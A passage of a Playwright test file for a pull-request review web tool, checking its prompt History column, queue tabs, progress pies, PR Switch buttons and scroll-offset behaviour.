// The History column, from a listing the route answers, minimised as a page
// that last left it so opens: the last stage on the header's ↺, and one click
// to open it beside Local -- the days by the local calendar, the titled
// session and the worktree's, the slash command marked, every row with its
// time and a copy button named by words, and the search narrowing the rows.
test('the History column lists what was sent by day and session', { skip }, async () => {
  const S = '6f1a2b3c-4d5e-4f60-8a9b-0c1d2e3f4a5b';
  const T = 'a1b2c3d4-e5f6-4a7b-8c9d-0e1f2a3b4c5d';
  // Fixed local times, so the day labels and the clock are the same at any
  // hour: five past midnight today, and ten to midnight the night before.
  const early = new Date();
  early.setHours(0, 5, 0, 0);
  const at = early.getTime();
  const listing = {
    prompts: [
      { at, text: '/code-review high', session: S, where: '' },
      { at: at - 15 * 60_000, text: 'fix the thing\nsecond line of the same prompt', session: S, where: '' },
      { at: at - 16 * 60_000, text: 'check the milestone line', session: T, where: 'data/wt-1' },
    ],
    sessions: { [S]: { title: 'A titled session' } },
    read: at, skipped: 0, version: 'v1',
  };
  // What the agent is typed, and what Local is saved, for the rows' ▶ and ↓;
  // and every read of the file, with its body. A read that hands the version
  // back is told `unchanged`, as the server tells it when the file has not
  // moved, so it leaves the rows alone. Answered in full, the read that
  // reopening the column starts would rebuild the rows whenever it landed, and
  // landing between the focus on a row's button and the Alt+H below would take
  // the focus to <body>, so the ↺ would never be given it. That loss of focus
  // is the page's own, for a read that does bring something: #244.
  const typed = [];
  let queue = [];
  const reads = [];
  const p = await newPage({
    init: () => localStorage.setItem('prcoder:history', 'off'),
    history: (r) => {
      const body = r.request().postDataJSON();
      reads.push(body);
      return r.fulfill({ json: body?.have === listing.version
        ? { enabled: true, unchanged: true, version: listing.version, read: listing.read }
        : { enabled: true, ...listing } });
    },
    pty: (ws) => ws.onMessage((m) => {
      const msg = JSON.parse(m);
      if (msg.type === 'input') typed.push(msg.data);
    }),
  });
  await p.route('**/api/queue', (r) => {
    if (r.request().method() === 'PUT') queue = r.request().postDataJSON().items;
    return r.fulfill({ json: queue });
  });
  const toggle = p.locator('#queue-history-toggle');
  // The file is read when the page opens, once and whole, so the last stage is
  // on the ↺ with the column minimised. Enter in the terminal is the next
  // prompt, which a second later has the file read again with the column still
  // minimised, so the stage keeps up.
  await p.waitForFunction(() => /^↺ \/code-review /.test(document.querySelector('#queue-history-toggle')?.textContent ?? ''));
  // The ↺ says the last stage: the newest command sent from the working copy
  // itself, how long ago, and nothing after it here; the hover has it in words.
  assert.match(await toggle.textContent(), /^↺ \/code-review (now|\d+[mh])$/);
  assert.match(await toggle.getAttribute('title'), /^show what you sent the coding agent \(Alt\+H\)\n\/code-review high, .+ \(Today 00:05\)$/);
  assert.deepEqual(reads, [{}], 'one read on opening');
  // Set as the socket opens: an Enter before that goes nowhere.
  await p.waitForFunction(() => sessionStorage.getItem('prcoder:pty'));
  assert.equal(await p.locator('#notices > li').count(), 0, 'and nothing to dismiss, with the ↺ saying it');
  assert.equal(await toggle.getAttribute('aria-pressed'), 'false');
  assert.equal(await p.locator('#queue-history').isVisible(), false, 'minimised, as it was left');
  assert.equal(await p.locator('#queue-body .tab', { hasText: /History/ }).count(), 0, 'and not a tab');
  const before = reads.length;
  const again = p.waitForResponse('**/api/history');
  await p.locator('#term-host textarea').press('Enter');
  await again;
  assert.equal(reads.length, before + 1, 'one read for the prompt sent');
  assert.equal(await p.locator('#queue-history').isVisible(), false, 'read with the column minimised');

  // Opening it reads once more, since what it holds may be as old as the
  // time it was shut, and says so on the button and in storage. Local stays
  // beside it.
  const opened = p.waitForResponse('**/api/history');
  await toggle.click();
  await opened;
  await p.waitForSelector('#queue-history .fold.day');
  assert.equal(reads.length, before + 2, 'the opening reads');
  assert.equal(await toggle.getAttribute('aria-pressed'), 'true');
  assert.match(await toggle.getAttribute('aria-label'), /^hide what you sent the coding agent/);
  assert.equal(await p.evaluate(() => localStorage.getItem('prcoder:history')), 'on');
  assert.match(await p.locator('#queue-body .tab.on').innerText(), /^Local/, 'beside the tab that was showing');
  assert.match(await toggle.textContent(), /^↺ \/code-review /, 'the same open as minimised');
  assert.match(await p.locator('#queue-body .history-pane .pull-note').innerText(), /^Read /, 'when the file was read, under the days');
  const days = await p.$$eval('#queue-body .fold.day', (gs) => gs.map((g) => ({
    label: g.querySelector('h3').firstChild.textContent, count: g.querySelector('.count').textContent, open: g.open,
    sessions: [...g.querySelectorAll('.session h4')].map((h) => h.textContent),
  })));
  assert.deepEqual(days, [
    { label: 'Today', count: '1', open: true, sessions: ['A titled session'] },
    { label: 'Yesterday', count: '2', open: true, sessions: ['A titled session', 'Session from 23:49 in data/wt-1'] },
  ]);
  const rows = await p.$$eval('#queue-body .item.history', (ls) => ls.map((l) => ({
    when: l.querySelector('.when').textContent, command: l.classList.contains('command'),
    cmd: l.querySelector('.cmd')?.textContent ?? null, text: l.querySelector('.text').textContent,
    ways: [...l.querySelectorAll('.actions button')].map((b) => `${b.textContent} ${b.getAttribute('aria-label')}`),
  })));
  const ways = ['▶ type this prompt into the coding agent again, to edit and send', '↓ copy this prompt into your queue', '⧉ copy this prompt'];
  assert.deepEqual(rows, [
    { when: '00:05', command: true, cmd: '/code-review', text: '/code-review high', ways },
    { when: '23:50', command: false, cmd: null, text: 'fix the thing\nsecond line of the same prompt', ways },
    { when: '23:49', command: false, cmd: null, text: 'check the milestone line', ways },
  ]);
  // ▶ types the prompt back in with nothing after it -- the turn is left to
  // edit and send, as every ▶ leaves it -- and its newline as a space, since
  // sendToClaude types no control character (docs/Security.md). The Enter
  // above is the one line typed so far.
  await p.locator('#queue-body .item.history .actions button').nth(3).click();
  for (let i = 0; typed.length < 2 && i < 100; i++) await new Promise((r) => setTimeout(r, 50));
  assert.deepEqual(typed, ['\r', 'fix the thing second line of the same prompt']);
  // ↓ copies it into Local, untagged, and says so; the row lands in the
  // list beside the column, which stays as it was.
  await p.locator('#queue-body .item.history .actions button').nth(7).click();
  await p.waitForFunction(() => document.querySelector('#toast')?.textContent.startsWith('added to your queue'));
  assert.deepEqual(queue.map((i) => [i.text, i.issue]), [['check the milestone line', null]]);
  await p.waitForFunction(() => document.querySelectorAll('#queue-list .item').length === 1);
  assert.equal(await p.locator('#queue-history .fold.day').count(), 2, 'the column is still there');
  // The search narrows the rows and each day's badge; the ↺ goes on saying
  // the stage, as it does minimised.
  await p.locator('#queue-history-search').fill('the');
  await p.waitForFunction(() => document.querySelectorAll('#queue-body .item.history').length === 2);
  assert.match(await toggle.textContent(), /^↺ \/code-review /, 'nothing of the search');
  await p.locator('#queue-history-search').fill('milestone');
  await p.waitForFunction(() => document.querySelectorAll('#queue-body .item.history').length === 1);
  assert.equal(await p.locator('#queue-body .fold.day').count(), 1, 'a day without a match is left out');
  // Its width is a gutter's, as the diff outline's is: a key moves it.
  const width = () => p.locator('#queue-history').evaluate((e) => e.getBoundingClientRect().width);
  const was = await width();
  await p.locator('#gut-history').press('ArrowLeft');
  assert.equal(Math.round(await width() - was), 10, 'ten pixels wider for a key to the left');
  await toggle.click();
  assert.equal(await p.locator('#queue-history').isVisible(), false);
  assert.equal(await p.evaluate(() => localStorage.getItem('prcoder:history')), 'off');
  // Alt+H presses the ↺, from the terminal too.
  await p.locator('#term-host textarea').focus();
  await p.keyboard.press('Alt+KeyH');
  assert.equal(await toggle.getAttribute('aria-pressed'), 'true');
  assert.equal(await p.locator('#queue-history').isVisible(), true);
  // Minimised from a row's button, the focus moves to the ↺ rather than
  // staying on a button that is no longer shown.
  await p.locator('#queue-history .item.history button').first().focus();
  await p.keyboard.press('Alt+KeyH');
  assert.equal(await p.locator('#queue-history').isVisible(), false);
  assert.equal(await p.evaluate(() => document.activeElement?.id), 'queue-history-toggle', 'the focus is on the ↺');
  await p.close();
});

// The rows are replaced when a read brings a prompt, and a button replaced
// between the press and the release gets no click.
test('a click on a History row is not lost to a read that lands during it', { skip }, async () => {
  const at = Date.now() - 60_000;
  const prompt = (n) => ({ at: at + n, text: `prompt ${n}`, session: null, where: '' });
  let answer;
  const p = await newPage({ history: async (r) => {
    if (r.request().postDataJSON()?.have !== 'v0') return r.fulfill({ json: { enabled: true, prompts: [prompt(0)], sessions: {}, read: at, skipped: 0, version: 'v0' } });
    await new Promise((done) => { answer = done; });
    return r.fulfill({ json: { enabled: true, prompts: [prompt(1), prompt(0)], sessions: {}, read: at, skipped: 0, version: 'v1' } });
  } });
  const row = p.locator('#queue-history .item.history', { hasText: 'prompt 0' });
  await row.waitFor();
  await noToast(p);
  await p.evaluate(() => document.querySelector('#queue-history .history-reload').click());
  await until('the read', () => answer);
  await row.hover();
  const box = await row.getByRole('button', { name: 'copy this prompt into your queue' }).boundingBox();
  await p.mouse.move(box.x + box.width / 2, box.y + box.height / 2);
  await p.mouse.down();
  const landed = p.waitForResponse('**/api/history');
  answer();
  await landed;
  await p.waitForTimeout(100);
  await p.mouse.up();
  await until('↓ to copy the prompt', async () => await toastText(p) === 'added to your queue: prompt 0');
  // And what it brought is drawn once the press is over.
  await p.locator('#queue-history .item.history', { hasText: 'prompt 1' }).waitFor({ timeout: 5000 });
  await p.close();
});

// Open is how the page knows the history is wanted, so only then is it read
// on a timer: every five seconds, in a page that is in view. A read that
// brings nothing leaves the rows alone; one that brings a prompt draws it as
// new. Minimised, nothing asks but the read after an Enter, and a prompt that
// one finds flashes the ↺. On Playwright's clock.
test('the History column reads again every five seconds while it is open, and marks what is new', { skip }, async () => {
  const at = Date.now() - 60_000;
  const prompt = (n, where = '') => ({ at: at + n, text: `prompt ${n}`, session: null, where });
  let listing = { prompts: [prompt(0)], sessions: {}, read: at, skipped: 0, version: 'v0' };
  const reads = [];
  const p = await newPage({ clock: true, history: (r) => {
    const body = r.request().postDataJSON();
    reads.push(body);
    return r.fulfill({ json: body?.have === listing.version
      ? { enabled: true, unchanged: true, version: listing.version, read: at }
      : { enabled: true, ...listing } });
  } });
  const more = (n, where) => { listing = { ...listing, prompts: [prompt(n, where), ...listing.prompts], version: `v${n}` }; };
  const settled = async (n) => {
    for (let i = 0; reads.length < n && i < 100; i++) await new Promise((r) => setTimeout(r, 20));
    await new Promise((r) => setTimeout(r, 100));
    return reads.length;
  };
  // Open by default, with no click.
  await p.waitForSelector('#queue-history .item.history');
  assert.equal(await p.locator('#queue-history-toggle').getAttribute('aria-pressed'), 'true');
  let n = await settled(1);
  const first = p.locator('#queue-history .item.history', { hasText: 'prompt 0' });
  const queueAction = first.getByRole('button', { name: 'copy this prompt into your queue' });
  await queueAction.focus();
  await p.locator('#queue-history .item.history').evaluate((e) => { e.dataset.kept = 'yes'; });
  await p.clock.fastForward(5000);
  assert.equal(await settled(n + 1), n + 1, 'one read for five seconds');
  assert.deepEqual(reads.at(-1), { have: 'v0' }, 'saying what is held');
  assert.equal(await p.locator('#queue-history .item.history').getAttribute('data-kept'), 'yes', 'an unchanged read rebuilds nothing');
  assert.equal(await p.locator('#queue-history .item.history.new').count(), 0);
  n += 1;
  // How focus is put back, not only where: a plain focus() would scroll the
  // column to the row. Two rows never overflow it, so this checks the option.
  await p.evaluate(() => {
    const focus = HTMLElement.prototype.focus;
    window.historyFocusScrolls = [];
    HTMLElement.prototype.focus = function (options) {
      if (this.closest('#queue-history')) window.historyFocusScrolls.push(!options?.preventScroll);
      return focus.call(this, options);
    };
  });
  more(1);
  await p.clock.fastForward(5000);
  await p.waitForSelector('#queue-history .item.history.new');
  assert.deepEqual(await p.locator('#queue-history .item.history.new .text').allInnerTexts(), ['prompt 1'], 'only the one that arrived');
  assert.equal(await queueAction.evaluate((button) => button === document.activeElement), true,
    'a changed read keeps focus on the same prompt action');
  assert.deepEqual(await p.evaluate(() => window.historyFocusScrolls), [false], 'without scrolling the column to it');
  // A second prompt a second later, through the read after an Enter, adds to
  // what is tinted: the first keeps the rest of its three seconds.
  more(2);
  await p.locator('#term-host textarea').press('Enter');
  await p.clock.fastForward(1000);
  await p.waitForSelector('#queue-history .item.history.new >> text=prompt 2');
  assert.deepEqual(await p.locator('#queue-history .item.history.new .text').allInnerTexts(), ['prompt 2', 'prompt 1'],
    'the first prompt is still tinted after the second arrives');
  // A key in the search box two seconds on rebuilds the row, which takes the
  // tint up two seconds in rather than from the start.
  await p.clock.fastForward(1000);
  await p.locator('#queue-history-search').fill('prompt');
  const delay = await p.locator('#queue-history .item.history.new', { hasText: 'prompt 1' }).evaluate((e) => parseFloat(e.style.animationDelay));
  assert.ok(delay <= -2000 && delay > -3000, `the tint picks up where it had got to, not from the start: ${delay}ms`);
  await p.locator('#queue-history-search').fill('');
  n = await settled(n + 2);
  // Minimised: the timer stops. The ↺ keeps its own time from what is held:
  // no command was sent, so it is the age of the last prompt, and it moves.
  await p.locator('#queue-history-toggle').click();
  assert.equal(await p.locator('#queue-history-toggle').textContent(), '↺ 1m');
  assert.match(await p.locator('#queue-history-toggle').getAttribute('title'), /\nLast prompt .+: prompt 2$/);
  await p.clock.fastForward(60_000);
  assert.equal(await p.locator('#queue-history-toggle').textContent(), '↺ 2m', 'the age moves');
  assert.equal(await settled(n), n, 'with no reads while it is minimised');
  // An Enter still has the file read, a second on. A worktree's prompt does
  // not flash the button, whose label leaves it out; one from here does.
  more(3, 'data/wt-1');
  await p.locator('#term-host textarea').press('Enter');
  await p.clock.fastForward(1000);
  n = await settled(n + 1);
  assert.equal(await p.locator('#queue-history-toggle.flash').count(), 0, 'no flash for a worktree prompt');
  more(4);
  await p.locator('#term-host textarea').press('Enter');
  await p.clock.fastForward(1000);
  await p.waitForSelector('#queue-history-toggle.flash');
  n = await settled(n + 1);
  // Opened once its moment has passed, the prompt that arrived minimised is
  // not drawn as new: a tint painted into the hidden column would start only
  // when the column was shown.
  await p.clock.fastForward(5000);
  assert.equal(await settled(n), n, 'still no reads while it is minimised');
  // Open again, in a page out of view: nothing, until it is back.
  await p.locator('#queue-history-toggle').click();
  await p.waitForSelector('#queue-history .item.history >> text=prompt 4');
  assert.equal(await p.locator('#queue-history .item.history.new').count(), 0, 'no tint for a prompt that arrived while minimised');
  n = await settled(n + 1);
  const view = (state) => p.evaluate((s) => {
    Object.defineProperty(document, 'visibilityState', { configurable: true, get: () => s });
    document.dispatchEvent(new Event('visibilitychange'));
  }, state);
  await view('hidden');
  await p.clock.fastForward(20_000);
  assert.equal(await settled(n), n, 'no reads while the page is hidden');
  await view('visible');
  assert.equal(await settled(n + 1), n + 1, 'and one on coming back');
  await p.close();
});

// A read can take away the row the focus is on: the focus stays in the
// column, on that prompt's day while the day is still listed, else on ⟳.
test('a History read that takes away the focused row leaves the focus in the column', { skip }, async () => {
  const at = Date.now() - 60_000;
  const prompt = (n, when = at + n) => ({ at: when, text: `prompt ${n}`, session: null, where: '' });
  let listing = { prompts: [prompt(1), prompt(0)], sessions: {}, read: at, skipped: 0, version: 'v0' };
  const p = await newPage({ clock: true, history: (r) => {
    const body = r.request().postDataJSON();
    return r.fulfill({ json: body?.have === listing.version
      ? { enabled: true, unchanged: true, version: listing.version, read: at }
      : { enabled: true, ...listing } });
  } });
  const rowOf = (n) => p.locator('#queue-history .item.history', { hasText: `prompt ${n}` });
  const focusedIs = (selector) => p.evaluate((s) => document.activeElement.matches(s), selector);
  await rowOf(0).waitFor();
  await rowOf(0).getByRole('button', { name: 'copy this prompt into your queue' }).focus();
  listing = { ...listing, prompts: [prompt(1)], version: 'v1' };
  await p.clock.fastForward(5000);
  await rowOf(0).waitFor({ state: 'detached' });
  assert.equal(await focusedIs('#queue-history details.day > summary'), true, 'on the day the prompt was in');
  // Three days back, so today's fold goes with the row.
  await rowOf(1).getByRole('button', { name: 'copy this prompt into your queue' }).focus();
  listing = { ...listing, prompts: [prompt(2, at - 3 * 24 * 60 * 60 * 1000)], version: 'v2' };
  await p.clock.fastForward(5000);
  await rowOf(1).waitFor({ state: 'detached' });
  assert.equal(await rowOf(2).count(), 1);
  assert.equal(await focusedIs('#queue-history .history-reload'), true, 'on ⟳ once the day is gone too');
  await p.close();
});

// The read after an Enter cannot join a read already out: that one may have
// looked at the file before the prompt was written. Here the timer's read is
// held, answering what the file held when it was asked, and the Enter's read
// comes due while it is out; the prompt still shows without waiting for the
// next tick. The clock is paused, so that tick never comes on its own: on the
// running clock it came four seconds later, and the test passed without the
// fix.
test('a History read out when an Enter is sent is followed by another', { skip }, async () => {
  const at = Date.now() - 60_000;
  const prompt = (n) => ({ at: at + n, text: `prompt ${n}`, session: null, where: '' });
  let listing = { prompts: [prompt(0)], sessions: {}, read: at, skipped: 0, version: 'v0' };
  // `true` holds the next read; the route then puts its resolver here.
  let release = null;
  const reads = [];
  const p = await newPage({ clock: true, history: async (r) => {
    const body = r.request().postDataJSON();
    reads.push(body);
    // What the file held when the read looked, whenever it answers.
    const json = body?.have === listing.version
      ? { enabled: true, unchanged: true, version: listing.version, read: at }
      : { enabled: true, ...listing };
    if (release) await new Promise((res) => { release = res; });
    return r.fulfill({ json });
  } });
  await p.waitForSelector('#queue-history .item.history');
  for (let i = 0; i < 100 && reads.length < 1; i++) await new Promise((r) => setTimeout(r, 20));
  await new Promise((r) => setTimeout(r, 100));
  await p.clock.pauseAt(await p.evaluate(() => Date.now() + 100));
  const before = reads.length;
  release = true;
  await p.clock.fastForward(5000);
  for (let i = 0; i < 100 && release === true; i++) await new Promise((r) => setTimeout(r, 20));
  assert.notEqual(release, true, 'the timer\'s read is out and held');
  listing = { ...listing, prompts: [prompt(1), ...listing.prompts], version: 'v1' };
  await p.locator('#term-host textarea').press('Enter');
  await p.clock.fastForward(1000);
  const held = release;
  release = null;
  held();
  await p.waitForSelector('#queue-history .item.history >> text=prompt 1', { timeout: 5000 });
  assert.equal(reads.length, before + 2, 'the held read, then one more');
  await p.close();
});

// The history keeps a paste as its placeholder only, so a row that held one
// says so after ▶ or ↓, and a row that did not says nothing more.
test('▶ and ↓ on a history row that held a paste say the paste is missing', { skip }, async () => {
  const at = Date.now() - 60_000;
  const p = await newPage({ history: { prompts: [
    { at, text: 'fix this [Pasted text #1 +40 lines]', session: null, where: '' },
    { at: at - 1000, text: 'no paste here', session: null, where: '' },
  ], sessions: {}, read: at, skipped: 0 } });
  let queue = [];
  await p.route('**/api/queue', (r) => {
    if (r.request().method() === 'PUT') queue = r.request().postDataJSON().items;
    return r.fulfill({ json: queue });
  });
  await p.waitForSelector('#queue-history .item.history');
  // Set as the socket opens: a ▶ before that types nothing.
  await p.waitForFunction(() => sessionStorage.getItem('prcoder:pty'));
  const row = (text) => p.locator('#queue-body .item.history', { hasText: text }).locator('.actions button');
  const missing = '#notices > li[data-kind="paste-missing"]';
  await row('no paste').nth(0).click();
  await p.waitForTimeout(200);
  assert.equal(await p.locator(missing).count(), 0, 'nothing to say for a prompt without a paste');
  assert.equal(await p.locator('#toast').isHidden(), true);
  await row('fix this').nth(0).click();
  assert.match(await p.locator(`${missing} .text`).textContent(), /^Typed in without its pasted text: /);
  await row('fix this').nth(1).click();
  await p.waitForFunction((sel) => document.querySelector(sel)?.textContent.startsWith('Added to your queue without its pasted text'), `${missing} .text`);
  assert.equal(await p.locator(missing).count(), 1, 'the second replaces the first');
  assert.deepEqual(queue.map((i) => i.text), ['fix this [Pasted text #1 +40 lines]']);
  await p.close();
});

// A fold's progress is a pie, not `3/5`: one size at any count, and full is a
// disc. The figure it gives up is its accessible name. A directory is needed
// for a directory's pie, and the fixture has none, so this page adds two: one
// half viewed, one all viewed.
test('folds show progress as a pie named by its figure', { skip }, async () => {
  const fresh = await newPage();
  const extra = [['src/a.js', true], ['src/b.js', false], ['src/sub/c.js', true]]
    .map(([path, viewed]) => ({ ...files[0], path, viewed }));
  const all = [...files, ...extra];
  await fresh.route('**/api/status', (r) => r.fulfill({ json: {
    ...status, pr: { ...pr, files: all },
  } }));
  await fresh.reload();
  await fresh.waitForSelector('#pr-head .pr-title');
  const pie = (sel) => fresh.locator(`${sel} > summary .mark`).evaluate((el) => ({
    label: el.getAttribute('aria-label'), role: el.getAttribute('role'),
    p: el.style.getPropertyValue('--p'), full: el.classList.contains('full'),
    tick: /✓/.test(getComputedStyle(el, '::after').content),
  }));

  // The description's section holding the queue's unticked line.
  assert.deepEqual(await pie('.md-section:has(h3:text-is("Before merging"))'),
    { label: '0 of 1 done', role: 'img', p: '0', full: false, tick: false });

  // The Files tab's own, by changed lines rather than files: two of the five
  // are viewed, and they are two of the four big ones. The figure is the tab's
  // name and tooltip, not the mark's, which is hidden: the label beside it
  // already says what a name on it would. Once every file is viewed it is the
  // ✓ circle instead -- the tab-done test pins that name exactly.
  const n = files[0].additions;
  const tab = await fresh.locator('#pr-head .tab', { hasText: 'Files' }).evaluate((el) => ({
    name: el.getAttribute('aria-label'), title: el.title,
    p: el.querySelector('.mark').style.getPropertyValue('--p'),
    hidden: el.querySelector('.mark').getAttribute('aria-hidden'),
  }));
  const name = `Files (2/5): ${2 * n} of ${4 * n + 1} changed lines viewed`;
  assert.deepEqual(tab, { name, title: name, p: String(2 * n / (4 * n + 1)), hidden: 'true' });

  await fresh.locator('#pr-head .tab', { hasText: 'Files' }).click();
  // By changed lines, as the tab's is; src/'s two files are the same size.
  assert.deepEqual(await pie('.dir[data-dir="src/"]'),
    { label: `1 of 2 files, ${n} of ${2 * n} changed lines viewed`, role: 'img', p: '0.5', full: false, tick: false });
  // And a full one is the ✓ circle a finished tab leads with.
  assert.deepEqual(await pie('.dir[data-dir="src/sub/"]'),
    { label: `1 of 1 files, ${n} of ${n} changed lines viewed`, role: 'img', p: '1', full: true, tick: true });
  assert.equal(await fresh.locator('#pr-body .count').count(), 0, 'no fraction left beside a fold');
  await fresh.close();
});

// Deleted is newest first too, so a delete you did not mean is at the top to be
// restored. Its own page: the queue here is one with tombstones in it.
test('Deleted lists the most recently deleted first', { skip }, async () => {
  const fresh = await newPage();
  const gone = (text, deletedAt) => ({ text, done: false, issue: null, deleted: true, deletedAt });
  const queue = [gone('never stamped', null), gone('deleted first', 1000), gone('deleted last', 3000),
    { text: 'still here', done: false, issue: null, deleted: false }];
  await fresh.route('**/api/queue', (r) => r.fulfill({ json: queue }));
  await fresh.route('**/api/status', (r) => r.fulfill({ json: { ...status, queue } }));
  await fresh.reload();
  await fresh.waitForSelector('#queue-body .item');
  await fresh.locator('#queue-body .tab', { hasText: 'Deleted' }).click();
  assert.deepEqual(await fresh.locator('#queue-body .item .text').allTextContents(),
    ['deleted last', 'deleted first', 'never stamped']);
  await fresh.close();
});

// A Local item about one of this repository's pull requests has the PRs tab's
// Switch after its text, through the same route and under the same guard, and
// `here` instead when it is the pull request on screen (#12 in the fixture).
// An issue, another repository's pull request and a Completed item get neither.
test('a Local item about a pull request has a Switch to it, disabled by uncommitted work', { skip }, async () => {
  const fresh = await newPage();
  const item = (text, extra) => ({ text, done: false, issue: null, repo: null, kind: null, deleted: false, ...extra });
  const queue = [
    item('Review the queue tabs', { issue: 30, kind: 'pull', issueUrl: `${REPO}/pull/30` }),
    item('An older one, no link', { issue: 31, kind: 'pull' }),
    item('The one on screen', { issue: 12, kind: 'pull', issueUrl: pr.url }),
    item('Saved before links were', { issue: 12, kind: 'pull' }),
    item('An issue', { issue: 58, kind: 'issue', issueUrl: `${REPO}/issues/58` }),
    item('Someone else\'s', { issue: 5, kind: 'pull', repo: 'cli/cli', issueUrl: 'https://github.com/cli/cli/pull/5' }),
    item('Done with it', { issue: 40, kind: 'pull', issueUrl: `${REPO}/pull/40`, done: true }),
  ];
  await fresh.route('**/api/queue', (r) => r.fulfill({ json: queue }));
  await fresh.route('**/api/status', (r) => r.fulfill({ json: { ...status, queue } }));
  await fresh.reload();
  await fresh.waitForSelector('#queue-body .item');
  const rowOf = (text) => fresh.locator('#queue-body .item', { has: fresh.locator('.text', { hasText: text }) });
  assert.equal(await fresh.locator('#queue-body .item .pr-go').count(), 2, 'Switch on the two other pull requests only');
  assert.equal(await rowOf('The one on screen').locator('.tag.here').count(), 1, 'the one on screen is here');
  assert.equal(await rowOf('Saved before links were').locator('.tag.here').count(), 1, 'so is one without its link');
  assert.equal(await rowOf('An older one').locator('.pr-go').getAttribute('title'), 'Check out #31 here');
  const switched = [];
  await fresh.route('**/api/pr/switch', (r) => { switched.push(r.request().postDataJSON()); return r.fulfill({ json: { ...status, queue } }); });
  await rowOf('Review the queue tabs').locator('.pr-go').click();
  await fresh.waitForFunction(() => document.querySelector('#notices > li[data-kind="switched"]')?.textContent.includes('Switched to'));
  await rowOf('An older one').locator('.pr-go').click();
  for (let i = 0; switched.length < 2 && i < 100; i++) await fresh.waitForTimeout(50);
  assert.deepEqual(switched, [{ url: `${REPO}/pull/30` }, { number: 31 }], 'by its link, or by number without one');
  // Uncommitted work disables it, as it does the PRs tab's, and committing it
  // enables it again -- from the poll alone, which brings the same list and
  // pull request: nothing else redraws the rows here.
  const poll = async (dirtyFiles) => {
    await fresh.route('**/api/status', (r) => r.fulfill({ json: { ...status, queue, dirtyFiles } }));
    const polled = fresh.waitForResponse('**/api/status');
    await fresh.evaluate(() => document.getElementById('pr-refresh').click());
    await polled;
  };
  const go = rowOf('Review the queue tabs').locator('.pr-go');
  await poll(['a.js']);
  await fresh.waitForFunction(() => document.querySelector('#queue-body .item .pr-go')?.disabled, null, { timeout: 5000 });
  assert.equal(await go.getAttribute('title'), 'Commit or stash your changes first');
  await poll([]);
  await fresh.waitForFunction(() => document.querySelector('#queue-body .item .pr-go')?.disabled === false, null, { timeout: 5000 });
  assert.equal(await go.getAttribute('title'), 'Check out #30 here');
  await fresh.locator('#queue-body .tab[data-tab="done"]').click();
  await fresh.waitForSelector('#queue-body .item .text >> text=Done with it');
  assert.equal(await fresh.locator('#queue-body .item .pr-go').count(), 0, 'nothing on Completed');
  await fresh.close();
});

// In a fork-headed checkout the pull request on screen can be the parent
// repository's, and its number names a different pull request here: a Local
// item about this repository's #12 is not `here` while the parent's #12 is
// on screen, and has a Switch to it.
test('a Local item is `here` by its link, not its number', { skip }, async () => {
  const fresh = await newPage();
  const queue = [{ text: 'Our own twelve', done: false, issue: 12, repo: null, kind: 'pull', deleted: false, issueUrl: `${REPO}/pull/12` }];
  const parents = { ...pr, url: 'https://github.com/upstream/heal-vlmd-AI-pipeline/pull/12' };
  await fresh.route('**/api/queue', (r) => r.fulfill({ json: queue }));
  await fresh.route('**/api/status', (r) => r.fulfill({ json: { ...status, queue, pr: parents } }));
  await fresh.reload();
  await fresh.waitForSelector('#queue-body .item .pr-go');
  assert.equal(await fresh.locator('#queue-body .item .tag.here').count(), 0);
  assert.equal(await fresh.locator('#queue-body .item .pr-go').getAttribute('title'), 'Check out #12 here');
  await fresh.close();
});

// The strip stays put while the list scrolls under it, and each tab keeps its
// own offset: forty Local rows scrolled, a visit to Completed starts at its
// top, and Local is where it was on the way back. A poll landing meanwhile
// (the queue's own repaint) keeps the offset too.
test('the queue\'s tabs stay above a list that scrolls, each tab at its own offset', { skip }, async () => {
  const fresh = await newPage();
  const queue = Array.from({ length: 40 }, (_, n) => ({ text: `item ${n}`, done: n % 2 === 1, issue: null, deleted: false }));
  await fresh.route('**/api/queue', (r) => r.fulfill({ json: queue }));
  await fresh.route('**/api/status', (r) => r.fulfill({ json: { ...status, queue } }));
  await fresh.reload();
  await fresh.waitForSelector('#queue-body .item');
  const where = () => fresh.evaluate(() => {
    const list = document.getElementById('queue-list');
    return { top: list.scrollTop, scrolls: list.scrollHeight > list.clientHeight, strip: !!document.querySelector('#queue-head .tabs'), inList: !!list.querySelector('.tabs') };
  });
  assert.deepEqual(await where(), { top: 0, scrolls: true, strip: true, inList: false }, 'the strip is in the head, the rows in the list');
  await fresh.evaluate(() => { document.getElementById('queue-list').scrollTop = 150; });
  await fresh.waitForFunction(() => document.getElementById('queue-list').scrollTop === 150);
  await fresh.locator('#queue-body .tab', { hasText: 'Completed' }).click();
  assert.equal((await where()).top, 0, 'Completed opens at its top');
  await fresh.evaluate(() => { document.getElementById('queue-list').scrollTop = 60; });
  await fresh.waitForFunction(() => document.getElementById('queue-list').scrollTop === 60);
  await fresh.locator('#queue-body .tab', { hasText: 'Local' }).click();
  assert.equal((await where()).top, 150, 'Local is where it was');
  await fresh.locator('#queue-body .tab', { hasText: 'Completed' }).click();
  assert.equal((await where()).top, 60, 'and so is Completed');
  await fresh.close();
});

// A tab drawn shorter than when it was left has its offset clamped; once its
// content grows, the offset it wanted comes back. No tab does this as of
// 2026-11-17, so the groups are hidden by hand while the tab is drawn, and
// shown again as a painter filling them in would.
test('a tab whose content grows after it is drawn gets its offset back', { skip }, async () => {
  const many = Array.from({ length: 40 }, (_, n) => ({ number: 200 + n, title: `issue ${n}`, url: `https://github.com/gaurav/prcoder/issues/${200 + n}`,
    updatedAt: '2026-10-01T00:00:00Z', body: '', milestone: null, labels: [] }));
  const { fresh } = await issuesPage({ ...ISSUES, issues: many, total: 40, listed: 40 });
  const top = () => fresh.evaluate(() => document.getElementById('queue-list').scrollTop);
  await fresh.evaluate(() => { document.getElementById('queue-list').scrollTop = 600; });
  await fresh.waitForFunction(() => document.getElementById('queue-list').scrollTop === 600);
  await fresh.locator('#queue-body .tab[data-tab="local"]').click();
  await fresh.addStyleTag({ content: '#queue-list .issue-groups { display: none }' });
  await fresh.locator('#queue-body .tab[data-tab="issues"]').click();
  assert.ok(await top() < 600, 'clamped while the groups are not there');
  // Past the clamp's own scroll event, which must not take the offset with it.
  await fresh.evaluate(() => new Promise((r) => { requestAnimationFrame(() => requestAnimationFrame(r)); }));
  await fresh.evaluate(() => { for (const s of document.querySelectorAll('style')) if (s.textContent.includes('.issue-groups { display: none }')) s.remove(); });
  await fresh.waitForFunction(() => document.getElementById('queue-list').scrollTop === 600, null, { timeout: 5000 });
  await fresh.close();
});

// The clamp's own scroll event is ignored, and only that one. Firefox can
// deliver a scroll away and back as one late event that reads the clamped
// offset again; until 2026-11-23 that was ignored too, so the list jumped to
